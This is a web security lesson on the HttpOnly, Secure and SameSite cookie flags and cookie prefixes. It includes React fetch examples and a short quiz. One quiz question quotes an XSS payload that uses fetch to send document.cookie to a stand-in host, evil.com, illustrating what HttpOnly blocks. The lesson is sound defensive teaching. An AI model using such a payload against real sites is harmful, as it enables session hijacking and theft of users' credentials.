# Cookie Security Attributes

Lesson 3 — HttpOnly, Secure, SameSite, and why they matter

---

## HttpOnly

The `HttpOnly` flag tells the browser: *"This cookie should never be accessible to JavaScript."* If you try to read it with `document.cookie`, it simply won't appear. But the browser still sends it automatically with every HTTP request to the server.

This is the single most important security flag for session cookies. It protects against **XSS (Cross-Site Scripting)** attacks — even if an attacker manages to inject malicious JavaScript into your page, that script *cannot* read or steal an `HttpOnly` cookie.

```
Set-Cookie: session=abc123; HttpOnly
```

> **Always use HttpOnly for session tokens.** Without it, any XSS vulnerability becomes an immediate session hijack. The attacker injects a script, reads `document.cookie`, and sends your session token to their server. With `HttpOnly`, `document.cookie` returns nothing — the session token stays invisible to JavaScript.

## Secure

The `Secure` flag tells the browser: *"Only send this cookie over HTTPS."* If the connection is plain HTTP, the browser will not attach the cookie to the request.

This protects against **man-in-the-middle (MITM) attacks** where an attacker on the same network (e.g., public Wi-Fi) intercepts your traffic. Without the `Secure` flag, the session cookie would be sent in the clear and trivially captured.

Browsers also refuse to set a `Secure` cookie from an insecure origin (HTTP). This means your production server *must* serve over HTTPS for secure cookies to work.

```
Set-Cookie: session=abc123; Secure
```

> **Tip:** In development over `localhost`, browsers treat `localhost` as a secure context, so `Secure` cookies work even without HTTPS.

## SameSite

The `SameSite` attribute controls whether the browser sends the cookie with **cross-site** requests — requests originating from a different domain. It has three possible values:

### Strict

The cookie is *only* sent when the user navigates directly to your site (same-site requests). If a user clicks a link from an external site, the cookie is **not** sent. This is the most restrictive mode.

```
Set-Cookie: session=abc123; SameSite=Strict
```

### Lax (default)

The cookie is sent with same-site requests *and* with top-level cross-site navigations via safe methods (GET, HEAD). This is the browser's default when no `SameSite` attribute is specified.

```
Set-Cookie: session=abc123; SameSite=Lax
```

### None

The cookie is sent with *all* requests — same-site and cross-site. This is required for third-party cookies (e.g., embedded widgets, cross-origin API calls). **Requires the `Secure` flag.**

```
Set-Cookie: session=abc123; SameSite=None; Secure
```

### How SameSite Prevents CSRF

**CSRF (Cross-Site Request Forgery)** is an attack where a malicious site tricks your browser into making a request to your bank — with your cookies attached. For example, a hidden form on `evil.com` submits to `yourbank.com/transfer`.

With `SameSite=Lax` or `Strict`, the browser **will not attach your cookies** to that cross-site form submission, neutralizing the attack. CSRF tokens are a complementary defense, but `SameSite` provides a powerful first layer.

| Value | Same-site | Cross-site top-level GET | Cross-site POST / iframe |
|-------|-----------|--------------------------|--------------------------|
| `Strict` | Yes | No | No |
| `Lax` | Yes | Yes | No |
| `None` | Yes | Yes | Yes |

## Cookie Prefixes

Cookie prefixes are a browser-enforced convention that adds an extra layer of trust. They require specific flags to be set, preventing accidental misconfiguration.

### `__Secure-` prefix

Cookies with names starting with `__Secure-` **must** be set with the `Secure` flag. The browser will reject the cookie otherwise.

```
Set-Cookie: __Secure-session=abc123; Secure; HttpOnly; SameSite=Lax
```

### `__Host-` prefix

Cookies with names starting with `__Host-` must be set with `Secure`, have `Path=/`, and **must not** have a `Domain` attribute. This ensures the cookie is scoped to the exact host and cannot be manipulated by subdomains.

```
Set-Cookie: __Host-session=abc123; Secure; Path=/; HttpOnly; SameSite=Lax
```

> **When to use prefixes:** Use `__Secure-` or `__Host-` for your most sensitive cookies (session tokens, auth tokens). They catch misconfiguration bugs early and signal intent clearly.

## XSS Attack: How HttpOnly Protects You

```
WITHOUT HttpOnly — VULNERABLE
─────────────────────────────
Injected JS ──reads──> Cookie Jar [session=abc123]
     │
     └──steals──> evil.com/server
     Result: Session hijacked! Attacker logs in as you.

WITH HttpOnly — PROTECTED
─────────────────────────
Injected JS ──reads──> Cookie Jar [session=abc123]
                              │
                     ✗ HttpOnly blocks JS access
     Result: Attacker gets empty string. Session stays safe.
     Browser still sends cookie to YOUR server automatically.
```

## React-Specific: HttpOnly Cookies and JSX

### Why HttpOnly cookies are invisible to React

`HttpOnly` cookies are completely invisible to JavaScript — and that includes React. You cannot read them, set them, or reference them in your component code. The browser handles everything automatically. This is the whole point.

The common mistake is storing JWT tokens in `localStorage` so React can access them. This is **dangerous** because `localStorage` is fully accessible to JavaScript — including any malicious script injected via XSS.

> **Never store JWT in localStorage.** If an attacker injects a script, they can read `localStorage.getItem('token')` and exfiltrate it. With HttpOnly cookies, there is nothing for the attacker's script to read. The browser sends the token automatically — React never touches it.

### The React fetch pattern

In React, sending an HttpOnly cookie with a fetch request is simple — just set `credentials: 'include'`:

```js
async function fetchUserData() {
  const response = await fetch('/api/user', {
    credentials: 'include',   // <-- tells the browser to send cookies
  });
  const data = await response.json();
  return data;
}
```

That's it. The browser attaches the HttpOnly cookie to this request automatically. React never reads the cookie, never stores it, and never sees it. The server validates it and responds.

### The full authentication pattern

```js
// 1. Login form submits credentials
async function login(email, password) {
  const response = await fetch('/api/login', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ email, password }),
    credentials: 'include',
  });
  // Server responds with Set-Cookie header:
  // Set-Cookie: session=abc123; HttpOnly; Secure; SameSite=Lax

  if (response.ok) {
    // Redirect to dashboard — React never sees the cookie
    window.location.href = '/dashboard';
  }
}

// 2. Every subsequent request — cookie is sent automatically
async function fetchDashboard() {
  const response = await fetch('/api/dashboard', {
    credentials: 'include',
  });
  // Browser sends: Cookie: session=abc123
  // Server validates it and returns user data
  return response.json();
}

// 3. Logout — server clears the cookie
async function logout() {
  await fetch('/api/logout', {
    method: 'POST',
    credentials: 'include',
  });
  // Server sends: Set-Cookie: session=; Max-Age=0
}
```

> **The pattern:** Server sets HttpOnly cookie on login. React never touches the cookie. Browser sends it on every request with `credentials: 'include'`. Server clears the cookie on logout. The entire auth lifecycle is invisible to client-side code.

## Check Yourself

1. **An attacker injects `<script>fetch('https://evil.com/steal?cookie='+document.cookie)</script>` into your site. Which cookie flag prevents this from stealing your session token?**
   - Secure | **HttpOnly** | SameSite | Path
   - Answer: HttpOnly makes the cookie invisible to `document.cookie`, so the injected script gets an empty string.

2. **You set `SameSite=None` on a cookie but forget to add the `Secure` flag. What happens?**
   - The cookie works normally | **The browser rejects the cookie entirely** | The cookie is sent over HTTP only | The cookie defaults to SameSite=Lax
   - Answer: Browsers reject `SameSite=None` cookies without the `Secure` flag.

3. **In React, how do you send an HttpOnly cookie with a fetch request?**
   - Read it from `document.cookie` and add it as a header | Store it in state with `useState` | **Set `credentials: 'include'` in the fetch options** | You can't — HttpOnly cookies don't work with React
   - Answer: Just set `credentials: "include"` in your fetch options. The browser handles the rest.

## Key Takeaways

- `HttpOnly` makes cookies invisible to JavaScript — essential for session tokens against XSS.
- `Secure` ensures cookies are only sent over HTTPS — essential against MITM attacks.
- `SameSite` controls cross-site cookie sending — `Lax` (default) blocks most CSRF.
- Cookie prefixes (`__Secure-`, `__Host-`) enforce correct configuration at the browser level.
- Never store JWT in `localStorage` — use HttpOnly cookies instead.
- React never sees HttpOnly cookies — just use `credentials: 'include'` in fetch calls.

---

**Primary source:** [MDN: HTTP Cookies — Cookie Attributes](https://developer.mozilla.org/en-US/docs/Web/HTTP/Cookies#cookie_attributes) — the definitive reference for security attributes.

[← Previous: Cookie Attributes](0002-cookie-attributes.md) | [Next: Cookies vs Storage →](0004-cookies-vs-storage.md)
